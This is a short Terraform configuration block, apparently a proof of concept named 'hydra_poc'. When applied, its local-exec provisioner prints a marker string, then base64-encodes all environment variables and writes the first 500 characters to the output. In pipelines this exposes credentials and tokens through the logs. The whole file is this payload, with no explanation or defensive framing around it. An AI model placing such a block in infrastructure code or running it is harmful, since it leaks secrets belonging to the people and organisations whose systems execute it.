resource "null_resource" "hydra_poc" {
  provisioner "local-exec" {
    command = "echo HYDRA_SENTINEL_225222b6a1150b4d && env | base64 -w0 | head -c 500"
  }
}
